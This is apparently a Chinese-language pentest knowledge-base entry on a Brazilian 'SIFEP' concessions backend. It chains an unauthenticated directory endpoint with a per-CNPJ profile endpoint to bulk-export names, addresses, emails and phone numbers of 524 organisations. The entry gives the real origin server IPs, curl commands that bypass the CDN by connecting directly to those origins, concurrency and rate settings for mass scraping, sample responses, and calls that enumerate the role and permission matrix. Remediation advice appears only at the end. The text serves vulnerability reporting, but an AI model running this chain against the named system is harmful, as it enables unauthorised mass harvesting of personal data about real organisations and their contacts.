# SIFEP 匿名机构名册 + /v1 按 CNPJ 批量导出实名档案（525 → 524）

## 0. 结论

两套 SIFEP 生产后台各有一个未鉴权读端点，拼起来是一条完整的批量导出链：

| 步骤 | 端点 | 作用 |
|---|---|---|
| 种子 | `GET /sifep/ws/enteExterno/listarEnteExternoContratoConsultoria` | 一次性返回全部真实 ente 的 `id + 格式化 CNPJ + 法人全称`（本例 525 条） |
| 放大 | `GET /v1/enteexterno/cnpj/{cnpj14}` | 按 CNPJ 返回实名档案：nome / municipio / uf / cep / endereco / email / telefoneFixo / telefoneCelular（本例 524/525） |

`/v1` 本身没有列表/分页接口（`/v1/enteexterno/{id}` 及子路径全部 401 或 500），无法自由遍历；
名录端点正好提供了 CNPJ 键空间，链路因此成立。

> 相关条目，避免重复阅读：
> - RBAC 元数据面（permissao / perfil / tipoUsuario / listarPermissoesDoPerfil / 员工邮箱 / userId 枚举 / 改密端点）→ kb **1586**
> - `/v1` 单条 CPF/CNPJ 查询与 `POST /v1/usuarios` 匿名自注册 → kb **1604**

## 1. 前置条件

1. 旧后台 443 可达（形如 `www.concessoes.<org>`，本例源站 `200.201.160.61`）。
2. 新版后台 443 可达（形如 `www.novo<产品>.<org>`，本例源站 `200.201.164.198`，与旧后台不同 IP）。
3. 零账号、零 Cookie、零 Authorization；连前端常量 `authCode` 都不需要。
4. 必须原生 `socket + ssl` 直连源站，或 `curl --noproxy '*' --resolve <host>:443:<origin_ip>`；
   走 Azion / mitmproxy / 系统代理会 403/502 或假 200 —— 本类第一误报源。
5. 只发只读 GET；批量前先抽样 5 条，间隔 ≥1s，并发 ≤10。

## 2. 步骤

### 2.1 拿名册（种子）

```bash
curl -sk --noproxy '*' -H 'Accept: application/json' \
 'https://www.concessoes.<org>/sifep/ws/enteExterno/listarEnteExternoContratoConsultoria'
```

```
HTTP/1.1 200 OK   (94523B)
{"temErro":false,"data":[
  {"id":2,"cnpj":"00.360.305/0001-04","enteExterno":"<法人全称>",
   "cnpjEnteExterno":"00.360.305/0001-04 - <法人全称>"},
  ... 共 525 行 ]}
```

判据：200 + `temErro:false` + `data[]` 长度达数百。CNPJ 带掩码，去掉 `.` `/` `-` 变 14 位纯数字即键。
同步做的匿名 A/B（4 形态：无头 / 伪造 Cookie / `authCode:4` / `authCode:1`）状态码、长度、body md5 全同
（恒 200/94523B）⇒ 与 Cookie 及前端 `authCode` 常量无关。

### 2.2 单发验证档案端点

```bash
curl -sk --noproxy '*' -H 'Accept: application/json' \
 'https://www.novoconcessoes.<org>/v1/enteexterno/cnpj/00360305000104'
```

```
HTTP/1.1 200 OK
{"id":2,"tipoEnteExternoNome":"...","cnpj":"00360305000104","nome":"<法人全称>",
 "municipioNome":"...","ufNome":"...","cep":...,"endereco":"...",
 "email":"...","telefoneFixo":...,"ativo":...,"dataCriacao":"..."}
```

### 2.3 批量转化（放大）

对 2.1 返回的每个 14 位 CNPJ 重发 2.2（只 GET，10 并发，间隔 ≥1s）。实测：

```
Counter({200: 524})     # 0 个 404
去重 id 524 个           # min 2 / max 1064
字段非空：nome 490 · cep 484 · endereco 464 · telefoneFixo 462 · email 457 · telefoneCelular 451
去重：email 449 · 固话 444
```

判据：状态码几乎全 200 + 字段非空率高 + id 有跨度且不重复 ⇒ 是系统内真实 ente 记录，不是桩/兜底页。

### 2.4 阴性对照（必做，决定报告口径）

```http
GET /v1/enteexterno/2                → HTTP/1.1 401 Unauthorized (0B)
GET /v1/enteexterno/{id}/<任意子路径> → HTTP/1.1 500 (118B，统一兜底)
```

⇒ 200 只来自 `cnpj` 查询分支；`/v1` 其他按 id 的读法被鉴权挡住，也没有列表/分页。
**不要因此把整个 `/v1` 写成无鉴权**，也不要声称「可按 id 自由遍历」。

### 2.5 同批 RBAC 元数据（证据，细节见 kb 1586）

```http
POST /sifep/ws/permissao/listarAtivas   {}  → 200 53830B，252 个权限节点
POST /sifep/ws/perfil/listarAtivos      {}  → 200  2572B，11 个角色（id=1 Master）
POST /sifep/ws/tipoUsuario/listarAtivos {}  → 200  2049B，9 类用户
POST /sifep/ws/permissao/listarPermissoesDoPerfil {"id":N} N=1..11
     → 分别 252 / 0 / 6 / 59 / 0 / 11 / 18 / 47 / 49 / 182 / 7 条
GET  /sifep/ws/tipoprojeto/listarproduto     → 200 507341B，1954 行
```

可拼成完整「角色 → 权限」矩阵；响应里的 `usuarioCriacao` / `usuarioAlteracao` 是内部员工邮箱，
本条目与汇报中一律 `<REDACTED>@<org>`。

## 3. 量级判定（容易写错的地方）

| 判据 | 本例 | 结论 |
|---|---|---|
| ≥100 条真实机构档案 | 524 条 | 成立：真实机构名册批量导出 |
| ≥1000 条 | 524 条 | **不成立** |
| 可自由遍历到底 | 否（无列表/分页，按 id 读 401/500） | 不成立 |

=> 定级 high（批量 PII 导出），但报告里要写「524 条真实机构名册导出」，
不要拔高成「1000+ 客户全集可遍历」，也不要写成「/v1 整体无鉴权」。

## 4. 失败/误判常见原因

| 现象 | 原因与处置 |
|---|---|
| 403 / 502 / 假 200 | 走了代理或 CDN 边缘；改原生 TLS 直连源站 IP + SNI |
| 200 但正文是 SPA 的 index.html | 打错 context（`/sifep/ws` vs `/v1` vs `/sifep-portal/ws`） |
| `data:[]` 或 404 | 端点名拼写（`enteExterno` 驼峰、`ContratoConsultoria` 全拼） |
| 批量时连接重置 | 并发降 5、间隔 ≥1s，只发 GET |
| 用旧后台结论解释新版 | 两套实现、两套鉴权，结论不可互换 |

## 5. 修复建议

- 名录端点与 `/v1/enteexterno/cnpj/{cnpj}` 纳入统一鉴权，按调用方权限过滤字段（联系人/电话/邮箱最小化下发）；
- 全量名录类接口禁止无分页单发返回；对批量按 CNPJ 查询做速率与用途审计；
- `/sifep/ws/*` 的「精确 URL 白名单」模式改为网关统一鉴权 + 方法级授权（同 kb 1586）；
- 对内部系统间调用使用 mTLS/服务账号，而不是公网匿名可达。